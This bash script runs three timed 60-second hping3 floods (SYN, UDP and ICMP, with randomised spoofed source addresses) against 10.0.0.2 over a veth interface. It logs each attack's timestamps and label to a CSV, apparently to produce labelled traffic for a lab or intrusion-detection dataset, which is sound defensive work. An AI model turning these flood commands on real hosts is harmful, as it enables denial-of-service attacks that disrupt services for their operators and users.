#!/usr/bin/env bash

set -euo pipefail

LOG="logs/attacks_scenario1.csv"
TARGET="10.0.0.2"
IFACE="veth0"

while [[ $# -gt 0 ]]; do
  case "$1" in
    --log)
      LOG="$2"
      shift 2
      ;;
    --target)
      TARGET="$2"
      shift 2
      ;;
    --iface)
      IFACE="$2"
      shift 2
      ;;
    *)
      shift 1
      ;;
  esac
done

mkdir -p "$(dirname "$LOG")"
echo "start_ts,end_ts,label,attack_type" > "$LOG"

sleep 120

start_ts=$(date +%s)
timeout 60 hping3 -S "$TARGET" -i u1000 -p 80 --rand-source --interface "$IFACE" || true
end_ts=$(date +%s)
echo "$start_ts,$end_ts,1,syn_flood" >> "$LOG"

sleep 60

start_ts=$(date +%s)
timeout 60 hping3 "$TARGET" --udp -i u1000 -p 80 --rand-source --interface "$IFACE" || true
end_ts=$(date +%s)
echo "$start_ts,$end_ts,1,udp_flood" >> "$LOG"

sleep 60

start_ts=$(date +%s)
timeout 60 hping3 "$TARGET" --icmp -i u1000 --rand-source --interface "$IFACE" || true
end_ts=$(date +%s)
echo "$start_ts,$end_ts,1,icmp_flood" >> "$LOG"

sleep 120
